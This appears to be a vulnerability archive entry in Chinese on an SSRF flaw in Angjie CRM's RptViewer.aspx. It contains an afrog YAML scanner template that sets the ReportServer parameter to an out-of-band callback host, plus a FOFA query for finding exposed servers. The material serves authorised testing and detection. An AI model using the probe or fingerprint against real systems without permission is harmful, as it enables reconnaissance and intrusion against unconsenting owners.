---
title: 'angjie-crm-rptviewer-ssrf: 昂捷CRM-RptViewer.aspx存在SSRF漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 昂捷CRM-RptViewer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/angjie-crm-rptviewer-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/j92WKCdiKlf5okz4ROkMUFnV02bf5WdT4zqA9QwyGUIYredEZMV9zlN0BMtZOUXNtLaByxEzwrIJjJDY4MsKm1wsKpUMKI1aqo3dFv9p0BHCMhutGzlangk
references:
- https://www.ddpoc.com/DVB-2025-9831.html
- https://www.gm7.org/archives/32778
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.mhtsec.com/807/
---

# angjie-crm-rptviewer-ssrf: 昂捷CRM-RptViewer.aspx存在SSRF漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/j92WKCdiKlf5okz4ROkMUFnV02bf5WdT4zqA9QwyGUIYredEZMV9zlN0BMtZOUXNtLaByxEzwrIJjJDY4MsKm1wsKpUMKI1aqo3dFv9p0BHCMhutGzlangk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：昂捷CRM-RptViewer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

昂捷CRM RptViewer.aspx存在SSRF漏洞，攻击者可以利用该漏洞获取服务器敏感信息。fofa: (body="CheckSilverlightInstalled()" && body="AllowHtmlPopupwindow") || body="/ClientBin/slEnjoy.App.xap"

## PoC

```yaml
id: angjie-crm-rptviewer-ssrf

info:
  name: 昂捷CRM-RptViewer.aspx存在SSRF漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |-
    昂捷CRM RptViewer.aspx存在SSRF漏洞，攻击者可以利用该漏洞获取服务器敏感信息。
    fofa: (body="CheckSilverlightInstalled()" && body="AllowHtmlPopupwindow") || body="/ClientBin/slEnjoy.App.xap"
  reference:
    - https://vip.bdziyi.com/58463/
  tags: angjie,SSRF
  created: 2025/09/05

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: GET
      path: /WebForms/RptViewer.aspx?ReportServer={{oobHTTP}}
    expression: response.status == 200 && oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_angjie-crm-rptviewer-ssrf-昂捷crm-rptviewer-aspx存在ssrf漏洞.yaml`](../../pocs/2025/2025_angjie-crm-rptviewer-ssrf-昂捷crm-rptviewer-aspx存在ssrf漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/angjie-crm-rptviewer-ssrf.yaml
- https://www.ddpoc.com/DVB-2025-9831.html
- https://www.gm7.org/archives/32778
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.mhtsec.com/807/
